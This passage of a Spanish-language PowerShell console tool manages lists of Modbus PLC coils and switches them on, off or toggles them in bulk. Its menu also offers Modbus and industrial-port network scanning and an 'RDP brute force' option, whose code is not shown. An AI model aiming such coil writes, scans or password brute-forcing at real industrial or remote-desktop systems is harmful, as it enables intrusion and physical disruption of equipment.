            default { Write-Host "  Usa 1, 2 o q" -ForegroundColor DarkGray }
        }
        Write-Host ""
    }
}

# ============================================================
#  MULTI-COIL - Mostrar lista actual
# ============================================================
function Show-CoilList {
    if ($script:CoilList.Count -eq 0) {
        Write-Host "  (Lista vacia - no hay coils registrados)" -ForegroundColor DarkGray
        return
    }
    Write-Host ""
    Write-Host ("  {0,-4} {1,-18} {2,-10} {3,-8} {4,-8} {5}" -f "#","IP","Puerto","UnitID","Coil","Etiqueta") -ForegroundColor DarkCyan
    Write-Host ("  " + "-"*65) -ForegroundColor DarkGray
    for ($i = 0; $i -lt $script:CoilList.Count; $i++) {
        $c = $script:CoilList[$i]
        Write-Host ("  {0,-4} {1,-18} {2,-10} {3,-8} {4,-8} {5}" -f ($i+1), $c.IP, $c.Port, $c.UnitID, $c.CoilAddress, $c.Label) -ForegroundColor White
    }
    Write-Host ""
}

# ============================================================
#  MULTI-COIL - Gestion detallada (agregar / quitar / editar)
# ============================================================
function Invoke-MultiCoilManager {
    Write-Banner
    Write-Host "  --- Administrador de Dispositivos / Coils ---" -ForegroundColor Cyan

    while ($true) {
        Write-Host ""
        Show-CoilList
        Write-Host "  [A] Agregar coil        [E] Editar coil" -ForegroundColor Yellow
        Write-Host "  [D] Eliminar coil       [C] Limpiar lista" -ForegroundColor Yellow
        Write-Host "  [O] Encender todos      [X] Apagar todos" -ForegroundColor Yellow
        Write-Host "  [S] Encender seleccion  [Z] Apagar seleccion" -ForegroundColor Yellow
        Write-Host "  [Q] Volver al menu" -ForegroundColor DarkGray
        Write-Host ""
        $op = (Read-Host "  Opcion").ToLower()

        switch ($op) {

            # ---- AGREGAR ----
            "a" {
                Write-Host ""
                Write-Host "  -- Nuevo coil --" -ForegroundColor Cyan

                $label = Read-Host "  Etiqueta / nombre (ej: Motor_Banda_1)"
                if ($label -eq "") { $label = "Coil_$($script:CoilList.Count + 1)" }

                $ip = Read-Host "  IP del PLC"
                if ($ip -eq "") { Write-Host "  IP requerida." -ForegroundColor Red; break }

                $portIn = Read-Host "  Puerto Modbus [502]"
                $port   = if ($portIn -eq "") { 502 } else { [int]$portIn }

                $unitIn = Read-Host "  Unit ID [1]"
                $unit   = if ($unitIn -eq "") { 1 } else { [int]$unitIn }

                $coilIn = Read-Host "  Coil Address"
                if ($coilIn -eq "") { Write-Host "  Coil address requerido." -ForegroundColor Red; break }
                $coil = [int]$coilIn

                $script:CoilList.Add(@{
                    Label       = $label
                    IP          = $ip
                    Port        = $port
                    UnitID      = $unit
                    CoilAddress = $coil
                })
                Write-Host "  [OK] Coil '$label' agregado (total: $($script:CoilList.Count))" -ForegroundColor Green
            }

            # ---- EDITAR ----
            "e" {
                if ($script:CoilList.Count -eq 0) { Write-Host "  Lista vacia." -ForegroundColor Yellow; break }
                Show-CoilList
                $idxIn = Read-Host "  Numero de coil a editar"
                $idx   = [int]$idxIn - 1
                if ($idx -lt 0 -or $idx -ge $script:CoilList.Count) { Write-Host "  Numero invalido." -ForegroundColor Red; break }

                $c = $script:CoilList[$idx]
                Write-Host "  (Enter para mantener el valor actual)" -ForegroundColor DarkGray

                $v = Read-Host "  Etiqueta [$($c.Label)]"
                if ($v -ne "") { $c.Label = $v }

                $v = Read-Host "  IP [$($c.IP)]"
                if ($v -ne "") { $c.IP = $v }

                $v = Read-Host "  Puerto [$($c.Port)]"
                if ($v -ne "") { $c.Port = [int]$v }

                $v = Read-Host "  Unit ID [$($c.UnitID)]"
                if ($v -ne "") { $c.UnitID = [int]$v }

                $v = Read-Host "  Coil Address [$($c.CoilAddress)]"
                if ($v -ne "") { $c.CoilAddress = [int]$v }

                $script:CoilList[$idx] = $c
                Write-Host "  [OK] Coil actualizado." -ForegroundColor Green
            }

            # ---- ELIMINAR ----
            "d" {
                if ($script:CoilList.Count -eq 0) { Write-Host "  Lista vacia." -ForegroundColor Yellow; break }
                Show-CoilList
                $idxIn = Read-Host "  Numero de coil a eliminar"
                $idx   = [int]$idxIn - 1
                if ($idx -lt 0 -or $idx -ge $script:CoilList.Count) { Write-Host "  Numero invalido." -ForegroundColor Red; break }
                $removed = $script:CoilList[$idx].Label
                $script:CoilList.RemoveAt($idx)
                Write-Host "  [OK] Coil '$removed' eliminado." -ForegroundColor Green
            }

            # ---- LIMPIAR ----
            "c" {
                $conf = Read-Host "  Confirmar limpiar toda la lista? [s/N]"
                if ($conf -match '^[Ss]') {
                    $script:CoilList.Clear()
                    Write-Host "  [OK] Lista vaciada." -ForegroundColor Green
                }
            }

            # ---- ENCENDER TODOS ----
            "o" {
                if ($script:CoilList.Count -eq 0) { Write-Host "  Lista vacia." -ForegroundColor Yellow; break }
                Write-Host ""
                Write-Host "  Encendiendo todos los coils..." -ForegroundColor Yellow
                foreach ($c in $script:CoilList) {
                    Write-Host "  -> $($c.Label) ($($c.IP) coil $($c.CoilAddress))" -NoNewline
                    Invoke-ModbusWriteCoil -plcIP $c.IP -port $c.Port -unitID $c.UnitID `
                        -coilAddress $c.CoilAddress -Action "On" -Quiet
                }
            }

            # ---- APAGAR TODOS ----
            "x" {
                if ($script:CoilList.Count -eq 0) { Write-Host "  Lista vacia." -ForegroundColor Yellow; break }
                Write-Host ""
                Write-Host "  Apagando todos los coils..." -ForegroundColor Yellow
                foreach ($c in $script:CoilList) {
                    Write-Host "  -> $($c.Label) ($($c.IP) coil $($c.CoilAddress))" -NoNewline
                    Invoke-ModbusWriteCoil -plcIP $c.IP -port $c.Port -unitID $c.UnitID `
                        -coilAddress $c.CoilAddress -Action "Off" -Quiet
                }
            }

            # ---- ENCENDER SELECCION ----
            "s" {
                if ($script:CoilList.Count -eq 0) { Write-Host "  Lista vacia." -ForegroundColor Yellow; break }
                Show-CoilList
                Write-Host "  Ingresa los numeros separados por coma (ej: 1,3,5)" -ForegroundColor DarkGray
                $raw = Read-Host "  Coils a encender"
                $indices = $raw -split ',' | ForEach-Object { [int]$_.Trim() - 1 } |
                           Where-Object { $_ -ge 0 -and $_ -lt $script:CoilList.Count }
                foreach ($idx in $indices) {
                    $c = $script:CoilList[$idx]
                    Write-Host "  -> $($c.Label) ($($c.IP) coil $($c.CoilAddress))" -NoNewline
                    Invoke-ModbusWriteCoil -plcIP $c.IP -port $c.Port -unitID $c.UnitID `
                        -coilAddress $c.CoilAddress -Action "On" -Quiet
                }
            }

            # ---- APAGAR SELECCION ----
            "z" {
                if ($script:CoilList.Count -eq 0) { Write-Host "  Lista vacia." -ForegroundColor Yellow; break }
                Show-CoilList
                Write-Host "  Ingresa los numeros separados por coma (ej: 1,3,5)" -ForegroundColor DarkGray
                $raw = Read-Host "  Coils a apagar"
                $indices = $raw -split ',' | ForEach-Object { [int]$_.Trim() - 1 } |
                           Where-Object { $_ -ge 0 -and $_ -lt $script:CoilList.Count }
                foreach ($idx in $indices) {
                    $c = $script:CoilList[$idx]
                    Write-Host "  -> $($c.Label) ($($c.IP) coil $($c.CoilAddress))" -NoNewline
                    Invoke-ModbusWriteCoil -plcIP $c.IP -port $c.Port -unitID $c.UnitID `
                        -coilAddress $c.CoilAddress -Action "Off" -Quiet
                }
            }

            "q" { return }

            default { Write-Host "  Opcion no valida." -ForegroundColor DarkGray }
        }
    }
}

# ============================================================
#  MULTI-COIL - Control rapido (usa la lista guardada)
# ============================================================
function Invoke-QuickMultiControl {
    Write-Banner
    Write-Host "  --- Control Rapido Multi-Coil ---" -ForegroundColor Cyan

    if ($script:CoilList.Count -eq 0) {
        Write-Host ""
        Write-Host "  [!] La lista de coils esta vacia." -ForegroundColor Yellow
        Write-Host "      Ve al menu [6] para agregar dispositivos primero." -ForegroundColor DarkGray
        Pause-Menu
        return
    }

    Write-Host ""
    Show-CoilList
    Write-Host "  Comandos disponibles:" -ForegroundColor Yellow
    Write-Host "   o  = Encender TODOS           x  = Apagar TODOS" -ForegroundColor White
    Write-Host "   on <nums> = Encender lista     off <nums> = Apagar lista" -ForegroundColor White
    Write-Host "   t  <nums> = Toggle lista       q  = Volver" -ForegroundColor White
    Write-Host ""
    Write-Host "  Ejemplo: 'on 1,3'   'off 2,4,5'   't 1,2,3'" -ForegroundColor DarkGray

    # Tabla de ultimo estado conocido por indice
    $lastStates = @{}
    for ($i = 0; $i -lt $script:CoilList.Count; $i++) { $lastStates[$i] = "Off" }

    while ($true) {
        Write-Host ""
        $input = (Read-Host "  Accion").Trim()

        if ($input -eq "q") { return }

        # --- ENCENDER TODOS ---
        if ($input -eq "o") {
            Write-Host "  Encendiendo todos..." -ForegroundColor Yellow
            for ($i = 0; $i -lt $script:CoilList.Count; $i++) {
                $c = $script:CoilList[$i]
                Write-Host ("  [{0}] {1}" -f ($i+1), $c.Label) -NoNewline
                Invoke-ModbusWriteCoil -plcIP $c.IP -port $c.Port -unitID $c.UnitID `
                    -coilAddress $c.CoilAddress -Action "On" -Quiet
                $lastStates[$i] = "On"
            }
            continue
        }

        # --- APAGAR TODOS ---
        if ($input -eq "x") {
            Write-Host "  Apagando todos..." -ForegroundColor Yellow
            for ($i = 0; $i -lt $script:CoilList.Count; $i++) {
                $c = $script:CoilList[$i]
                Write-Host ("  [{0}] {1}" -f ($i+1), $c.Label) -NoNewline
                Invoke-ModbusWriteCoil -plcIP $c.IP -port $c.Port -unitID $c.UnitID `
                    -coilAddress $c.CoilAddress -Action "Off" -Quiet
                $lastStates[$i] = "Off"
            }
            continue
        }

        # --- ON / OFF / TOGGLE con lista ---
        if ($input -match '^(on|off|t)\s+(.+)$') {
            $cmd     = $Matches[1].ToLower()
            $numPart = $Matches[2]
            $indices = $numPart -split ',' |
                       ForEach-Object { [int]$_.Trim() - 1 } |
                       Where-Object { $_ -ge 0 -and $_ -lt $script:CoilList.Count }

            if ($indices.Count -eq 0) {
                Write-Host "  [!] Ninguno de los numeros indicados es valido." -ForegroundColor Red
                continue
            }

            foreach ($idx in $indices) {
                $c = $script:CoilList[$idx]
                $action = switch ($cmd) {
                    "on"  { "On" }
                    "off" { "Off" }
                    "t"   { if ($lastStates[$idx] -eq "On") { "Off" } else { "On" } }
                }
                Write-Host ("  [{0}] {1}" -f ($idx+1), $c.Label) -NoNewline
                Invoke-ModbusWriteCoil -plcIP $c.IP -port $c.Port -unitID $c.UnitID `
                    -coilAddress $c.CoilAddress -Action $action -Quiet
                $lastStates[$idx] = $action
            }
            continue
        }

        Write-Host "  Usa: o | x | on 1,2 | off 1,2 | t 1,2 | q" -ForegroundColor DarkGray
    }
}

# ============================================================
#  MENU PRINCIPAL
# ============================================================
function Show-Menu {
    Write-Banner
    Write-Host "  [1] Control Rapido       (ON / OFF / Toggle - un coil)" -ForegroundColor White
    Write-Host "  [2] Control Completo     (con detalles Modbus - un coil)" -ForegroundColor White
    Write-Host "  [3] Escanear red       - Dispositivos Modbus puerto 502" -ForegroundColor White
    Write-Host "  [4] Escanear red       - Puertos industriales y de administracion" -ForegroundColor White
    Write-Host "  [5] Fuerza Bruta RDP" -ForegroundColor White
    Write-Host "  [6] Administrar Coils    (agregar / editar / encender-apagar varios)" -ForegroundColor Cyan
    Write-Host "  [7] Control Rapido Multi (ON / OFF / Toggle - varios coils guardados)" -ForegroundColor Cyan
    Write-Host "  [8] Control Ventilador   (SET/RESET compartido con HMI)" -ForegroundColor Green
    Write-Host "  [9] Salir" -ForegroundColor White
    Write-Host ""
    $opt = Read-Host "  Selecciona una opcion"
    return $opt
}

# ============================================================
#  LOOP PRINCIPAL
# ============================================================
while ($true) {
    $opcion = Show-Menu

    switch ($opcion) {

        "1" { Invoke-QuickControl }

        "2" {
            Write-Banner
            Write-Host "  --- Control Completo de Coil Modbus ---" -ForegroundColor Cyan
            Write-Host ""

            $ipIn = Read-Host "  IP del PLC$(if ($script:SessionPLC.IP -ne '') { " [Enter=$($script:SessionPLC.IP)]" })"
            if ($ipIn -ne "") { $script:SessionPLC.IP = $ipIn }

            $script:SessionPLC.Port   = 502
            $script:SessionPLC.UnitID = 1

            $cIn = Read-Host "  Coil Address [$($script:SessionPLC.CoilAddress)]"
            if ($cIn -ne "") { $script:SessionPLC.CoilAddress = [int]$cIn }

            $aIn = Read-Host "  Accion [On/Off] (Enter = On)"
            $action = if ($aIn -eq "") { "On" } else { $aIn }

            Write-Host ""
            Invoke-ModbusWriteCoil -plcIP $script:SessionPLC.IP -port $script:SessionPLC.Port `
                -unitID $script:SessionPLC.UnitID -coilAddress $script:SessionPLC.CoilAddress `
                -Action $action

            Pause-Menu
        }

        "3" {
            Write-Banner
            Write-Host "  --- Escaneo Modbus TCP (paralelo) ---" -ForegroundColor Cyan
            Invoke-ModbusScan
            Pause-Menu
        }

        "4" {
            Write-Banner
            Write-Host "  --- Escaneo de puertos industriales (paralelo) ---" -ForegroundColor Cyan
            Invoke-CommonPortScan
            Pause-Menu
        }

        "5" { Invoke-RdpBruteForce }

        "6" { Invoke-MultiCoilManager }

        "7" { Invoke-QuickMultiControl }

        "8" { Invoke-VentiladorControl }

        "9" {
            Write-Host ""
            Write-Host "  Saliendo..." -ForegroundColor DarkGray
            exit 0
        }

        default {
            Write-Host "  Opcion no valida." -ForegroundColor Red
            Start-Sleep -Milliseconds 700
        }
    }
}
